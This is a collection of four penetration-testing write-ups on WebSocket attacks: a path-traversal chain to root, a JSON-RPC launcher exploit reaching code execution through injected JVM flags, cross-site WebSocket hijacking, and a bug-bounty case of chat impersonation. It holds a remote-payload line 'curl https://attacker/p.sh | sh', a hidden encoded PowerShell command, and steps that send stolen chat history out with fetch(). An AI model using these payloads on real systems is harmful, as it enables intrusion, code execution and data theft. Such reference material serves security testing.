# WebSockets — Techniques

4 step-by-step write-ups.

## Chaining tunneled footholds into root via maintenance path traversal

**Target:** N/A (reference: HACKTRICKS)

Once you get a low-priv shell through the tunnel, look for **root-owned maintenance workflows** reachable locally only (rollback, hotfix removal, restore, import, upgrade hooks, etc.). A recurring bug class is:

1. The service builds a path like `<trusted-base>/<user_input>`.
2. `../` is not canonicalized away or the final path is not verified to stay below the trusted base.
3. The privileged workflow later performs dangerous actions on the attacker-selected path such as `chmod +x`, `/bin/bash <path> --unattended`, or a root-owned restart hook.

In that situation, use the initial foothold to stage `/tmp/payload.sh` or `/var/tmp/payload.sh`, then supply a traversal like `../../../../../tmp/payload.sh`. This turns an internet-facing WebSocket tunnel into a full **unauthenticated-to-root chain** whenever the same proxy also reaches the localhost maintenance service.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Chaining JSON-RPC methods into RCE

**Target:** N/A (reference: HACKTRICKS)

The CurseForge exploit chains two unauthenticated calls:

1. `createModpack` → returns a new `MinecraftInstanceGuid` without user interaction.
2. `minecraftTaskLaunchInstance` → launches that GUID while accepting arbitrary JVM flags through `AdditionalJavaArguments`.

JNI/JVM diagnostic options then provide a turnkey RCE primitive. For example, cap the metaspace to force a crash and leverage the error hook for command execution:

```
-XX:MaxMetaspaceSize=16m -XX:OnOutOfMemoryError="cmd.exe /c powershell -nop -w hidden -EncodedCommand ..."
```

On Unix targets simply swap the payload with `/bin/sh -c 'curl https://attacker/p.sh | sh'`. This works even when you cannot touch the application code—controlling the JVM CLI is enough.

This “create resource → privileged launch” pattern appears often in updaters and launchers. Any time method (1) yields a server-tracked identifier and method (2) executes code or spawns a process with that identifier, check whether user-controlled arguments can be injected.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## WebSocket Vulnerabilities — Message Manipulation, Handshake Bypass, CSWSH

**Target:** N/A (reference: personal security KB)

1. Find WebSocket endpoints: check JS for 'new WebSocket', form action=wss://, Network tab
2. Check if messages are reflected into innerHTML — XSS vector
3. Test raw WS send bypassing any client-side encoding (Burp Repeater or direct ws.send())
4. If filter present: probe for keyword-based checks, try case variation (oNeRrOr), template literals (alert`1`), non-handler vectors
5. If IP banned: add X-Forwarded-For header to WS upgrade request (Burp Repeater HTTP tab)
6. For CSWSH: check WS upgrade request for CSRF token — if absent, host cross-origin WS exploit on attacker server
7. CSWSH exploit: open WS from attacker page, send READY to replay history, exfil each message via fetch()
8. Extract credentials/sensitive data from exfiltrated chat history

Root cause: N/A (reference technique, no target context)

---

## WebSocket chat impersonation - a server-issued sid plus a free username parameter, no binding between them

**Target:** redacted chat application (example.com)

**Severity/Bounty:** high - impersonate any user in the chat (first bounty, accepted within 3 days)

1. The chat feature: probing for reflected XSS and NoSQL injection gave nothing; Burp HTTP history showed the chat runs over a WebSocket, not plain HTTP.
2. Mid-flight message tampering returned 403 - the server rejects modified frames; removing or changing the sid parameter in the request also still returned 403.
3. Enumerate ALL WebSocket traffic in both directions: one response shows the server ISSUING A NEW sid to the user.
4. Combine: send a chat request carrying the fresh server-issued sid together with a CHANGED username parameter - accepted. The server never binds the sid to the authenticated identity, and the username is a free parameter on the message frame.
5. Result: send messages as any chosen username - impersonation of arbitrary chat users.
6. Technique: (1) when WS frames 403 on tampering, do not stop - enumerate every frame in both directions and look for server-issued tokens (new sid, refreshed session identifiers) that can be legitimately obtained, then replay them with OTHER parameters changed; (2) the classic WebSocket flaw shape: connection-level auth exists (the sid) but per-message identity (the username) is client-supplied and unbound - test each message parameter independently; (3) a freshly issued/rotated token often carries different behavior than the original one - the new sid bypassed checks the old sid enforced.

Root cause: The WebSocket layer issued a session id (sid) without binding it to the authenticated user's identity, and chat message frames accepted the username as an unvalidated client-supplied parameter, so a legitimately obtained sid combined with any username allowed sending messages as arbitrary users.

> Source: https://medium.com/@krishnast545/my-first-high-severity-bug-how-i-found-an-authentication-flaw-in-a-chat-feature-58fb0f939a4a
